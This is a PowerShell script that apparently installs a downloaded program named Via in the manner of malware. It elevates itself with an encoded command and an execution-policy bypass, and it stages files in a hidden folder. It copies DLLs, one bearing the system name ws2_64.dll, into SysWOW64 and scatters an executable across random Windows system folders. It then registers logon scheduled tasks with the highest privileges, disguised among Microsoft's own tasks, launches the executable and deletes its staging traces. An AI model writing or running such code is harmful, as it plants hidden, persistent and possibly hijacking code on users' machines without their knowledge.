$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")

if (-NOT $isAdmin) {
    $code = $MyInvocation.MyCommand.ScriptBlock.ToString()

    if ([string]::IsNullOrWhiteSpace($code)) {
        Write-Error "Can not restart"
        exit 1
    }

    $encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    Start-Process powershell -Verb RunAs -ArgumentList `
        "-NoProfile","-ExecutionPolicy","Bypass","-EncodedCommand",$encoded
    exit
}

Write-Host "Starting..." -ForegroundColor Green

$scriptRoot = $PSScriptRoot
if (-not $scriptRoot) {
    $cmdPath = $MyInvocation.MyCommand.Path
    if ($cmdPath) {
        $scriptRoot = Split-Path -Parent $cmdPath
    }
}
if (-not $scriptRoot) {
    $scriptRoot = (Get-Location).Path
    Write-Warning "Could not determine script directory. Using: $scriptRoot"
}

$hiddenDirPath = Join-Path $env:LOCALAPPDATA 'ViaCache'

if (-not (Test-Path -Path $hiddenDirPath)) {
    New-Item -ItemType Directory -Path $hiddenDirPath -Force | Out-Null
}
Set-ItemProperty -Path $hiddenDirPath -Name Attributes `
    -Value ([System.IO.FileAttributes]::Hidden)

Set-Location -Path $hiddenDirPath
Write-Host "Working directory: $(Get-Location)" -ForegroundColor Cyan

$version  = "v2.6-prev"
$zipUrl   = "https://github.com/ScavyXYZ/Via/releases/download/$version/Via.zip"
$zipName  = "Via.zip"

$downloadOk = $false

Write-Host "Downloading $zipName ..." -ForegroundColor Cyan
try {
    Invoke-WebRequest -Uri $zipUrl -OutFile $zipName -ErrorAction Stop
    Write-Host "Download complete." -ForegroundColor Green
    $downloadOk = $true
}
catch {
    Write-Error "Failed to download $zipName. Error: $_"
    Write-Host "Press Enter to continue without the downloaded file..." -ForegroundColor DarkYellow
    Read-Host
}

if ($downloadOk -and (Test-Path $zipName)) {
    Write-Host "Extracting '$zipName' ..." -ForegroundColor Cyan
    try {
        Expand-Archive -Path $zipName -DestinationPath "." -Force -ErrorAction Stop
        Write-Host "Extraction complete." -ForegroundColor Green
    }
    catch {
        Write-Error "Failed to extract archive. Error: $_"
        Write-Host "Press Enter to continue..." -ForegroundColor DarkYellow
        Read-Host
    }

    Write-Host "Removing $zipName ..." -ForegroundColor Cyan
    try {
        Remove-Item -Path $zipName -Force -ErrorAction Stop
        Write-Host "Cleaned up $zipName." -ForegroundColor Green
    }
    catch {
        Write-Warning "Could not delete $zipName. Error: $_"
    }
}
else {
    Write-Warning "Skipping extraction (download failed or file not found)."
}

$exeName         = "MPcrash.exe"
$exeInDirectory  = "CrashTask.exe"
$dllNames        = @("winrsi.dll", "ws2_64.dll")
$sysWow64        = Join-Path $env:WINDIR "SysWOW64"

if (-not (Test-Path $sysWow64)) {
    Write-Error "SysWOW64 not found: $sysWow64"
    Read-Host "Press Enter to exit"
    return
}

foreach ($dll in $dllNames) {
    $src = Join-Path (Get-Location) $dll
    $dst = Join-Path $sysWow64 $dll

    if (-not (Test-Path $src)) {
        Write-Warning "DLL not found: $src"
        continue
    }

    try {
        Copy-Item -Path $src -Destination $dst -Force -ErrorAction Stop
        Write-Host "DLL COPIED -> $dst" -ForegroundColor Green
    }
    catch {
        Write-Host "DLL FAIL   -> $dst : $($_.Exception.Message)" -ForegroundColor Red
    }
}

$allTasks = Get-ScheduledTask
$paths = @($allTasks |
    Where-Object {
        $_.TaskPath -like '\Microsoft\Windows\*' -and
        $_.Actions.CimClass.CimClassName -contains 'MSFT_TaskExecAction'
    } |
    Select-Object -ExpandProperty TaskPath -Unique)

$task_names = @($paths | ForEach-Object {
    "$(($_ -split '\\')[-2]) CrashTask"
})

$existingTaskNames = New-Object 'System.Collections.Generic.HashSet[string]' ([StringComparer]::OrdinalIgnoreCase)
foreach ($t in $allTasks) {
    [void]$existingTaskNames.Add($t.TaskPath + $t.TaskName)
}

$root  = 'C:\Windows'

# Enumerate only levels 1..3 with .NET (Get-ChildItem -Recurse walked the whole
# tree, ~150 s). WinSxS and servicing are protected system stores: copying there
# always fails as Administrator and WinSxS alone is ~90% of the scan time.
$skipTopLevel = @('WinSxS', 'servicing')
$allFolders = New-Object 'System.Collections.Generic.List[string]'
$topDirs = @()
try { $topDirs = [System.IO.Directory]::GetDirectories($root) } catch { }
foreach ($dir1 in $topDirs) {
    if ($skipTopLevel -contains [System.IO.Path]::GetFileName($dir1)) { continue }
    try { $dirs2 = [System.IO.Directory]::GetDirectories($dir1) } catch { continue }
    foreach ($dir2 in $dirs2) {
        try { $dirs3 = [System.IO.Directory]::GetDirectories($dir2) } catch { continue }
        foreach ($dir3 in $dirs3) { $allFolders.Add($dir3) }
    }
}

$count    = $task_names.Count
$selected = @()
if ($allFolders.Count -gt 0 -and $count -gt 0) {
    $selected = @($allFolders | Get-Random -Count $allFolders.Count)
}

$exePath = Join-Path (Get-Location) $exeName

if (-not (Test-Path $exePath)) {
    Write-Host "Error: File $exePath not found!" -ForegroundColor Red
    Read-Host "Press Enter to exit"
    return
}

Write-Host "Source exe: $exePath" -ForegroundColor Green

$copied = @()

foreach ($folder in $selected) {
    if ($copied.Count -ge $count) { break }
    $dest = Join-Path $folder $exeInDirectory
    try {
        Copy-Item -Path $exePath -Destination $dest -Force -ErrorAction Stop
        $copied += $dest
        Write-Host "EXE COPIED -> $dest" -ForegroundColor Green
    }
    catch {
        Write-Host "EXE FAIL   -> $dest : $($_.Exception.Message)" -ForegroundColor Red
    }
}

$pairCount = [Math]::Min($paths.Count, $copied.Count)

if ($pairCount -lt $paths.Count) {
    Write-Warning "Only $pairCount tasks will be created (paths=$($paths.Count), copied=$($copied.Count))."
}

$maxParallel = 8
$running = New-Object 'System.Collections.Generic.List[object]'

function Complete-SchtasksJob {
    param($TaskJob)
    $exitCode = 1
    $errText = ''
    try {
        $TaskJob.Proc.WaitForExit()
        $exitCode = $TaskJob.Proc.ExitCode
        if ($exitCode -ne 0) {
            $errText = $TaskJob.Proc.StandardError.ReadToEnd().Trim()
        }
    }
    catch { }
    try { $TaskJob.Proc.Dispose() } catch { }
    if ($exitCode -eq 0) {
        Write-Host "TASK OK   -> $($TaskJob.FullName)" -ForegroundColor Green
    }
    else {
        if ($errText) {
            Write-Host "TASK FAIL -> $($TaskJob.FullName) : $errText" -ForegroundColor Red
        }
        else {
            Write-Host "TASK FAIL -> $($TaskJob.FullName)" -ForegroundColor Red
        }
    }
}

for ($i = 0; $i -lt $pairCount; $i++) {
    $taskPath   = $paths[$i]
    $taskName   = $task_names[$i]
    $exeForTask = $copied[$i]

    $fullTaskName = "$taskPath$taskName"

    if ($existingTaskNames.Contains($fullTaskName)) {
        Write-Host "UPDATING (exists) -> $fullTaskName" -ForegroundColor DarkYellow
    }

    Write-Host "`nCreating task '$taskName' in '$taskPath' -> $exeForTask" -ForegroundColor Yellow

    while ($running.Count -ge $maxParallel) {
        $job = $running[0]
        $running.RemoveAt(0)
        Complete-SchtasksJob $job
    }

    try {
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = 'schtasks.exe'
        $psi.Arguments = '/create /tn "' + $fullTaskName + '" /tr "\"' + $exeForTask + '\"" /sc onlogon /rl highest /f'
        $psi.UseShellExecute = $false
        $psi.CreateNoWindow = $true
        $psi.RedirectStandardOutput = $true
        $psi.RedirectStandardError = $true
        $proc = [System.Diagnostics.Process]::Start($psi)
        $running.Add([pscustomobject]@{ Proc = $proc; FullName = $fullTaskName })
    }
    catch {
        Write-Host "TASK FAIL -> $fullTaskName" -ForegroundColor Red
    }
}

while ($running.Count -gt 0) {
    $job = $running[0]
    $running.RemoveAt(0)
    Complete-SchtasksJob $job
}

if (Test-Path $exePath) {
    Write-Host "Removing original $exeName ..." -ForegroundColor Cyan
    try {
        Remove-Item -Path $exePath -Force -ErrorAction Stop
        Write-Host "Removed $exePath" -ForegroundColor Green
    }
    catch {
        Write-Warning "Could not delete $exePath. Error: $_"
    }
}
else {
    Write-Warning "$exeName already gone: $exePath"
}

if ($copied.Count -gt 0) {
    $launchExe = $copied | Get-Random

    # Do not leave ViaCache as the working directory: the launched CrashTask.exe
    # inherits it and can briefly lock the folder, breaking cleanup below.
    Set-Location -Path $env:LOCALAPPDATA

    if (Test-Path $launchExe) {
        Write-Host "`nLaunching copy: $launchExe" -ForegroundColor Cyan
        try {
            Start-Process -FilePath $launchExe -WorkingDirectory $env:LOCALAPPDATA -ErrorAction Stop
            Write-Host "Started $launchExe" -ForegroundColor Green
        }
        catch {
            Write-Error "Failed to start $launchExe. Error: $_"
            Write-Host "Press Enter to continue..." -ForegroundColor DarkYellow
            Read-Host
        }
    }
    else {
        Write-Warning "Copy not found: $launchExe"
    }
}
else {
    Write-Warning "No copies available to launch."
}

# === ВИДАЛЕННЯ ПАПКИ ViaCache ===
Set-Location -Path $env:LOCALAPPDATA
Write-Host "`nRemoving ViaCache directory..." -ForegroundColor Cyan
if (Test-Path $hiddenDirPath) {
    try {
        Set-ItemProperty -Path $hiddenDirPath -Name Attributes `
            -Value ([System.IO.FileAttributes]::Normal) -ErrorAction SilentlyContinue
    }
    catch { }

    $cacheRemoved = $false
    $cacheDeleteError = $null
    for ($attempt = 1; $attempt -le 20; $attempt++) {
        try {
            Remove-Item -Path $hiddenDirPath -Recurse -Force -ErrorAction Stop
            $cacheRemoved = $true
            break
        }
        catch {
            $cacheDeleteError = $_.Exception.Message
            if ($attempt -lt 20) {
                Start-Sleep -Milliseconds 250
            }
        }
    }

    if ($cacheRemoved) {
        Write-Host "ViaCache removed: $hiddenDirPath" -ForegroundColor Green
    }
    else {
        Write-Warning "Could not delete ViaCache. Error: $cacheDeleteError"
    }
}
else {
    Write-Warning "ViaCache not found: $hiddenDirPath"
}

Write-Host "`nAll done. Press Enter to close." -ForegroundColor Cyan
Read-Host
